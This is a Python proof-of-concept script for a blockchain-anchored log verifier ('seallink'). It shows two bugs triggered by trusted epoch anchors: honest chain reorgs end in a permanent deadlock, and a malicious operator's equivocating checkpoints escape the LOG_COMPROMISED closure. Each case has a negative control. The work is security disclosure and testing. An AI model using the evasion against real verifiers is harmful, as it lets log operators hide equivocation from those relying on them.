#!/usr/bin/env python3
"""
PoC 02 — Surface 1 (verify_log_checkpoint line 10206 reorg_prev_checkpoint + TrustedEpochAnchor):
Empirically demonstrates TWO severe bugs on unmodified v1.0.0-draft.20 (e28f381) with strict
Draft 2020-12 JSON Schema validation enabled (enforce_schemas=True, require_jsonschema=True):

  2A. Honest Reorg Permanent Stateful Deadlock on >= 2 Handover Hops Above TrustedEpochAnchor:
      - Lineage: L0(TEA_term) -> L1(term) -> L2(seq=1 persisted in FencedJournal, then orphaned!).
      - Honest operator re-mines L2(seq=1, identical checkpoint_state_id) and mines L2(seq=2).
      - Calling verify_log_checkpoint(L2_seq2, ..., trusted_epoch_anchor=TEA_L0_term, reorg_prev_*)
        PERMANENTLY REFUSES CHAIN_FRAME_INVALID because inner rp_res call at line 10206 skips
        _authenticate_predecessor_chain (_verified_pred_denials_root != None) with journal=None
        while forwarding outer _anchor_lineage_verified=False!
      - Negative Control: Exact same call without TEA (or on 1-hop L0(TEA)->L1) ADMITS cleanly!
  2B. Equivocation LOG_COMPROMISED Detection Evasion on >= 2 Handover Hops Above TrustedEpochAnchor:
      - Same setup, except MALICIOUS operator equivocates L2(seq=1) during the reorg (different
        checkpoint_state_id != ex_head.checkpoint_state_id!) and mines L2(seq=2).
      - Calling verify_log_checkpoint(L2_seq2_equiv, ..., trusted_epoch_anchor=TEA_L0_term,
        reorg_prev_checkpoint=L2_seq1_equiv, ...) returns non-closing CHAIN_FRAME_INVALID with
        ZERO LOG_COMPROMISED closure persisted in FencedJournal (evading line 10241)!
      - Negative Control: Exact same call without TEA persists durable LOG_COMPROMISED closure!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

WORKTREE_TOOLS = str(Path(__file__).resolve().parents[2] / "tools")
sys.path.insert(0, WORKTREE_TOOLS)

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
J_SCOPE = ("main", GENESIS)


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc02-{lbl}".encode("utf-8")).hex()


def _bh(h: int, tag: str = "main") -> str:
    return sl.sha256(f"poc02-blk-{tag}-{h}".encode("utf-8")).hex()


def _kp(lbl: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc02:{lbl}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict[str, Any]) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]],
    opreturn_hex: str | None = None,
    blk_tag: str = "main",
) -> str:
    bh = _bh(h, blk_tag)
    ch["blocks"][bh] = h
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": bh,
        "confirmed_height": h,
        "inputs": copy.deepcopy(inputs),
        "outputs": outs,
    }
    if opreturn_hex is not None:
        tx["opreturn_hex"] = opreturn_hex
    ch["txs"][txid] = tx
    return bh


def _build_base() -> dict[str, Any]:
    tip_h = 750000
    now = 1770000000
    ch: dict[str, Any] = {
        "best_header_height": tip_h,
        "blocks": {_bh(tip_h): tip_h},
        "clock_watermark": now - 10,
        "comparison_peers": [{"hash_at_tip": _bh(tip_h), "healthy": True, "height": tip_h}],
        "genesis": GENESIS,
        "in_ibd": False,
        "names": {},
        "network": "main",
        "node_reachable": True,
        "now": now,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": _bh(tip_h), "height": tip_h},
            "start": {"hash": _bh(tip_h), "height": tip_h},
        },
        "tip_first_sight": now - 60,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_height": tip_h,
        "txindex": True,
        "txs": {},
    }
    k_own = _kp("own")
    k_role = _kp("role")
    k_seal = _kp("seal")
    own_pol = {"kind": "key", "pk": k_own["comp"]}
    seal_pol = {"kind": "key", "pk": k_seal["comp"]}
    seal_spk = _spk_hex(seal_pol)
    iss_name = "id/notary-reorg"
    iss_reg = {"txid": _h32("reg"), "vout": 0}
    nrec = sv.make_name_history(
        iss_name, iss_reg, own_pol, {"link": {"notary": k_role["xonly"]}},
        first_height=748000, update_height=749000,
    )
    for u in nrec["updates"]:
        uh = int(u["confirmed_height"])
        ubh = _bh(uh)
        u["block_hash"] = ubh
        ch["blocks"][ubh] = uh
    ch["names"][iss_name] = nrec
    iss_pin = {
        "name": iss_name,
        "owner_policy": own_pol,
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [k_role["xonly"]]},
    }

    fund_tx = _h32("fund")
    gen_tx = _h32("gen")
    _add_tx(ch, fund_tx, 749100, {"0": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(_h32("cb"), 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)])
    _add_tx(ch, gen_tx, 749110, {"0": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(fund_tx, 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)])
    l0_gen = {"txid": gen_tx, "vout": 0}

    # L0: seq=1 terminal handover
    l0_id = sl.compute_log_id("main", GENESIS, "notary", iss_name, iss_reg, l0_gen)
    l0_cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l0_gen, "handover_next_policy": seal_pol, "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": l0_id, "network": "main", "prev_log_outpoint": l0_gen,
        "role": "notary", "seq": 1, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    l0_cp1 = sl.sign_envelope(l0_cp1_p, [k_role["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l0_cp1, require_jsonschema=True) is None
    l0_tx1 = _h32("l0-tx1")
    ch["txs"][gen_tx]["outputs"]["0"]["spent_by_txid"] = l0_tx1
    _add_tx(ch, l0_tx1, 749200, {"1": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(gen_tx, 0, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l0_cp1)).hex())

    # L1: seq=1 terminal handover (predecessor=L0)
    l1_gen = {"txid": l0_tx1, "vout": 1}
    l1_id = sl.compute_log_id("main", GENESIS, "notary", iss_name, iss_reg, l1_gen, predecessor_log_id=l0_id, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    l1_cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l1_gen, "handover_next_policy": seal_pol, "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": l1_id, "network": "main", "predecessor_log_id": l0_id,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": l1_gen,
        "role": "notary", "seq": 1, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    l1_cp1 = sl.sign_envelope(l1_cp1_p, [k_role["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l1_cp1, require_jsonschema=True) is None
    l1_tx1 = _h32("l1-tx1")
    ch["txs"][l0_tx1]["outputs"]["1"]["spent_by_txid"] = l1_tx1
    _add_tx(ch, l1_tx1, 749300, {"1": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(l0_tx1, 1, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l1_cp1)).hex())

    # L2: seq=1 non-terminal (predecessor=L1) — initially confirmed in block B_old (h=749400)
    l2_gen = {"txid": l1_tx1, "vout": 1}
    l2_id = sl.compute_log_id("main", GENESIS, "notary", iss_name, iss_reg, l2_gen, predecessor_log_id=l1_id, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    l2_cp1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": l2_gen, "issuer": iss_pin, "log_id": l2_id, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1, "predecessor_log_id": l1_id,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": l2_gen,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp1 = sl.sign_envelope(l2_cp1_p, [k_role["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l2_cp1, require_jsonschema=True) is None
    l2_tx1_old = _h32("l2-tx1-old")
    ch["txs"][l1_tx1]["outputs"]["1"]["spent_by_txid"] = l2_tx1_old
    bh_old = _add_tx(ch, l2_tx1_old, 749400, {"1": {"script_pubkey_hex": seal_spk}}, inputs=[sv.make_segwit_input(l1_tx1, 1, witness_extra=[k_seal["comp"]], prevout_script_pubkey_hex=seal_spk)], opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l2_cp1)).hex(), blk_tag="old")

    tea_l0_term = {
        "checkpoint_state_id": sl.checkpoint_state_id(l0_cp1_p),
        "checkpoint_txid": l0_tx1,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": l0_gen,
        "handover_next_policy": seal_pol,
        "handover_next_vout": 1,
        "issuer_name": iss_name,
        "issuer_registration": iss_reg,
        "log_id": l0_id,
        "root_log_id": l0_id,
        "seq": 1,
        "terminal": True,
    }
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/TrustedEpochAnchor", tea_l0_term, require_jsonschema=True) is None

    return {
        "ch_before": ch,
        "bh_old": bh_old,
        "k_role": k_role,
        "k_seal": k_seal,
        "iss_pin": iss_pin,
        "seal_pol": seal_pol,
        "seal_spk": seal_spk,
        "l0_id": l0_id,
        "l0_cp1": l0_cp1,
        "l0_tx1": l0_tx1,
        "l1_id": l1_id,
        "l1_cp1": l1_cp1,
        "l1_tx1": l1_tx1,
        "l2_id": l2_id,
        "l2_gen": l2_gen,
        "l2_cp1": l2_cp1,
        "l2_cp1_p": l2_cp1_p,
        "l2_tx1_old": l2_tx1_old,
        "tea_l0_term": tea_l0_term,
    }


def main() -> None:
    assert sv.jsonschema_available(), "jsonschema MUST be available"
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    fx = _build_base()

    # Step 1: Warm up FencedJournal j_base with L2 seq=1 on pre-reorg chain (with TEA_L0_term)!
    j_base = sv.FencedJournal(_h32("j-base"), chain_scope=J_SCOPE)
    r_init = v.verify_log_checkpoint(
        fx["l2_cp1"], fx["l2_tx1_old"], sv.ChainView(fx["ch_before"]),
        predecessor_chain=[{"checkpoint": fx["l1_cp1"], "checkpoint_txid": fx["l1_tx1"]}],
        trusted_epoch_anchor=fx["tea_l0_term"],
        journal=j_base,
    )
    assert r_init.verdict == "ADMIT", f"Initial L2 seq=1 failed: {r_init}"
    assert fx["l1_id"] in j_base.log_heads and fx["l2_id"] in j_base.log_heads

    # =========================================================================
    # 2A: Honest Reorg -> Permanent Stateful Deadlock when TEA_L0_term is pinned!
    # =========================================================================
    ch_reorg_honest = copy.deepcopy(fx["ch_before"])
    ch_reorg_honest["blocks"].pop(fx["bh_old"], None)  # Orphan B_old!
    ch_reorg_honest["txs"].pop(fx["l2_tx1_old"], None)

    # Honest operator re-mines L2 seq=1 (SAME checkpoint_state_id!) as l2_tx1_new in B_new, plus L2 seq=2!
    l2_tx1_new = _h32("l2-tx1-new")
    l2_tx2_new = _h32("l2-tx2-new")
    ch_reorg_honest["txs"][fx["l1_tx1"]]["outputs"]["1"]["spent_by_txid"] = l2_tx1_new
    _add_tx(
        ch_reorg_honest, l2_tx1_new, 749400,
        {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": l2_tx2_new}},
        inputs=[sv.make_segwit_input(fx["l1_tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(fx["l2_cp1"])).hex(),
        blk_tag="new",
    )
    l2_cp1_sid = sl.checkpoint_state_id(fx["l2_cp1_p"])
    l2_cp2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, l2_cp1_sid).hex(),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["l2_gen"], "issuer": fx["iss_pin"], "log_id": fx["l2_id"],
        "network": "main", "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "predecessor_log_id": fx["l1_id"], "prev_checkpoint_id": l2_cp1_sid,
        "prev_log_outpoint": {"txid": l2_tx1_new, "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp2 = sl.sign_envelope(l2_cp2_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l2_cp2, require_jsonschema=True) is None
    _add_tx(
        ch_reorg_honest, l2_tx2_new, 749410,
        {"1": {"script_pubkey_hex": fx["seal_spk"]}},
        inputs=[sv.make_segwit_input(l2_tx1_new, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l2_cp2)).hex(),
        blk_tag="new",
    )
    rpr_honest = sl.rfc9162_inclusion_proof([sl.ckpt_leaf(1, l2_cp1_sid)], 0)
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/CheckpointsInclusionProof", rpr_honest, require_jsonschema=True) is None

    # POSITIVE EXPLOIT 2A: Honest L2 seq=2 catch-up after reorg WITH TEA_L0_term PERMANENTLY DEADLOCKS (CHAIN_FRAME_INVALID)!
    j_2a_exp = copy.deepcopy(j_base)
    res_2a_exp = v.verify_log_checkpoint(
        l2_cp2, l2_tx2_new, sv.ChainView(ch_reorg_honest),
        journal=j_2a_exp,
        trusted_epoch_anchor=fx["tea_l0_term"],
        reorg_prev_checkpoint=fx["l2_cp1"],
        reorg_prev_checkpoint_txid=l2_tx1_new,
        reorg_prev_checkpoints_proof=rpr_honest,
    )
    print(f"[2A EXPLOIT] Honest L2 reorg catch-up (2 hops above TEA_L0_term): verdict={res_2a_exp.verdict} refusal={res_2a_exp.refusal_code}")
    assert res_2a_exp.verdict == "REFUSE" and res_2a_exp.refusal_code == "CHAIN_FRAME_INVALID"

    # Also prove even supplying full predecessor_chain STILL deadlocks because _verified_pred_denials_root != None skips predecessor walk in rp_res!
    j_2a_exp2 = copy.deepcopy(j_base)
    res_2a_exp2 = v.verify_log_checkpoint(
        l2_cp2, l2_tx2_new, sv.ChainView(ch_reorg_honest),
        journal=j_2a_exp2,
        predecessor_chain=[
            {"checkpoint": fx["l1_cp1"], "checkpoint_txid": fx["l1_tx1"]},
            {"checkpoint": fx["l0_cp1"], "checkpoint_txid": fx["l0_tx1"]},
        ],
        trusted_epoch_anchor=fx["tea_l0_term"],
        reorg_prev_checkpoint=fx["l2_cp1"],
        reorg_prev_checkpoint_txid=l2_tx1_new,
        reorg_prev_checkpoints_proof=rpr_honest,
    )
    print(f"[2A EXPLOIT (even with full predecessor_chain)] verdict={res_2a_exp2.verdict} refusal={res_2a_exp2.refusal_code}")
    assert res_2a_exp2.verdict == "REFUSE" and res_2a_exp2.refusal_code == "CHAIN_FRAME_INVALID"

    # NEGATIVE CONTROL 2A: Exact same reorg catch-up WITHOUT TEA (passing full predecessor_chain) ADMITS cleanly!
    j_2a_ctrl = copy.deepcopy(j_base)
    res_2a_ctrl = v.verify_log_checkpoint(
        l2_cp2, l2_tx2_new, sv.ChainView(ch_reorg_honest),
        journal=j_2a_ctrl,
        predecessor_chain=[
            {"checkpoint": fx["l1_cp1"], "checkpoint_txid": fx["l1_tx1"]},
            {"checkpoint": fx["l0_cp1"], "checkpoint_txid": fx["l0_tx1"]},
        ],
        reorg_prev_checkpoint=fx["l2_cp1"],
        reorg_prev_checkpoint_txid=l2_tx1_new,
        reorg_prev_checkpoints_proof=rpr_honest,
    )
    print(f"[2A CONTROL] Exact same honest reorg catch-up WITHOUT TEA: verdict={res_2a_ctrl.verdict} max_seq={j_2a_ctrl.log_heads[fx['l2_id']]['max_seq']}")
    assert res_2a_ctrl.verdict == "ADMIT" and j_2a_ctrl.log_heads[fx["l2_id"]]["max_seq"] == 2

    # =========================================================================
    # 2B: Malicious Reorg Equivocation -> EVADES LOG_COMPROMISED Closure when TEA_L0_term is pinned!
    # =========================================================================
    ch_reorg_equiv = copy.deepcopy(fx["ch_before"])
    ch_reorg_equiv["blocks"].pop(fx["bh_old"], None)
    ch_reorg_equiv["txs"].pop(fx["l2_tx1_old"], None)

    # Malicious operator equivocates L2 seq=1 with a DIFFERENT batch_count=1 & batch_root (different checkpoint_state_id!)
    fake_batch_root, _ = sl.build_log_batch_root([sl.log_entry_digest(0x01, _h32("equiv-item"))])
    l2_cp1_equiv_p = {
        **fx["l2_cp1_p"],
        "batch_count": 1,
        "batch_root": fake_batch_root,
        "cumulative_entries_count": 1,
    }
    l2_cp1_equiv = sl.sign_envelope(l2_cp1_equiv_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l2_cp1_equiv, require_jsonschema=True) is None
    l2_cp1_equiv_sid = sl.checkpoint_state_id(l2_cp1_equiv_p)
    assert l2_cp1_equiv_sid != l2_cp1_sid

    l2_tx1_eq = _h32("l2-tx1-equiv")
    l2_tx2_eq = _h32("l2-tx2-equiv")
    ch_reorg_equiv["txs"][fx["l1_tx1"]]["outputs"]["1"]["spent_by_txid"] = l2_tx1_eq
    _add_tx(
        ch_reorg_equiv, l2_tx1_eq, 749400,
        {"1": {"script_pubkey_hex": fx["seal_spk"], "spent_by_txid": l2_tx2_eq}},
        inputs=[sv.make_segwit_input(fx["l1_tx1"], 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l2_cp1_equiv)).hex(),
        blk_tag="equiv",
    )
    l2_cp2_eq_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, l2_cp1_equiv_sid).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS,
        "genesis_seal_outpoint": fx["l2_gen"], "issuer": fx["iss_pin"], "log_id": fx["l2_id"],
        "network": "main", "next_log_policy": fx["seal_pol"], "next_log_vout": 1,
        "predecessor_log_id": fx["l1_id"], "prev_checkpoint_id": l2_cp1_equiv_sid,
        "prev_log_outpoint": {"txid": l2_tx1_eq, "vout": 1},
        "role": "notary", "seq": 2, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    l2_cp2_eq = sl.sign_envelope(l2_cp2_eq_p, [fx["k_role"]["sk"]])
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", l2_cp2_eq, require_jsonschema=True) is None
    _add_tx(
        ch_reorg_equiv, l2_tx2_eq, 749410,
        {"1": {"script_pubkey_hex": fx["seal_spk"]}},
        inputs=[sv.make_segwit_input(l2_tx1_eq, 1, witness_extra=[fx["k_seal"]["comp"]], prevout_script_pubkey_hex=fx["seal_spk"])],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(l2_cp2_eq)).hex(),
        blk_tag="equiv",
    )
    rpr_equiv = sl.rfc9162_inclusion_proof([sl.ckpt_leaf(1, l2_cp1_equiv_sid)], 0)

    # POSITIVE EXPLOIT 2B: With TEA_L0_term, equivocating L2 returns non-closing CHAIN_FRAME_INVALID & ZERO LOG_COMPROMISED closure!
    j_2b_exp = copy.deepcopy(j_base)
    res_2b_exp = v.verify_log_checkpoint(
        l2_cp2_eq, l2_tx2_eq, sv.ChainView(ch_reorg_equiv),
        journal=j_2b_exp,
        trusted_epoch_anchor=fx["tea_l0_term"],
        reorg_prev_checkpoint=l2_cp1_equiv,
        reorg_prev_checkpoint_txid=l2_tx1_eq,
        reorg_prev_checkpoints_proof=rpr_equiv,
    )
    cl_2b_exp = j_2b_exp.lookup_closure({"log_id": fx["l2_id"], "role": "notary", "subject_kind": "log"})
    print(f"[2B EXPLOIT] Equivocating L2 WITH TEA_L0_term: verdict={res_2b_exp.verdict} refusal={res_2b_exp.refusal_code} LOG_COMPROMISED={cl_2b_exp}")
    assert res_2b_exp.verdict == "REFUSE" and res_2b_exp.refusal_code == "CHAIN_FRAME_INVALID" and cl_2b_exp is None

    # NEGATIVE CONTROL 2B: Exact same equivocation WITHOUT TEA catches & persists durable LOG_COMPROMISED!
    j_2b_ctrl = copy.deepcopy(j_base)
    res_2b_ctrl = v.verify_log_checkpoint(
        l2_cp2_eq, l2_tx2_eq, sv.ChainView(ch_reorg_equiv),
        journal=j_2b_ctrl,
        predecessor_chain=[
            {"checkpoint": fx["l1_cp1"], "checkpoint_txid": fx["l1_tx1"]},
            {"checkpoint": fx["l0_cp1"], "checkpoint_txid": fx["l0_tx1"]},
        ],
        reorg_prev_checkpoint=l2_cp1_equiv,
        reorg_prev_checkpoint_txid=l2_tx1_eq,
        reorg_prev_checkpoints_proof=rpr_equiv,
    )
    cl_2b_ctrl = j_2b_ctrl.lookup_closure({"log_id": fx["l2_id"], "role": "notary", "subject_kind": "log"})
    print(f"[2B CONTROL] Same equivocating L2 WITHOUT TEA: verdict={res_2b_ctrl.verdict} refusal={res_2b_ctrl.refusal_code} LOG_COMPROMISED={cl_2b_ctrl.get('cause') if cl_2b_ctrl else None}")
    assert res_2b_ctrl.verdict == "REFUSE" and res_2b_ctrl.refusal_code == "LOG_COMPROMISED"
    assert cl_2b_ctrl is not None and cl_2b_ctrl["cause"] == "LOG_COMPROMISED"

    print("ALL PoC 02 EXPLOITS & NEGATIVE CONTROLS PASSED!")


if __name__ == "__main__":
    main()
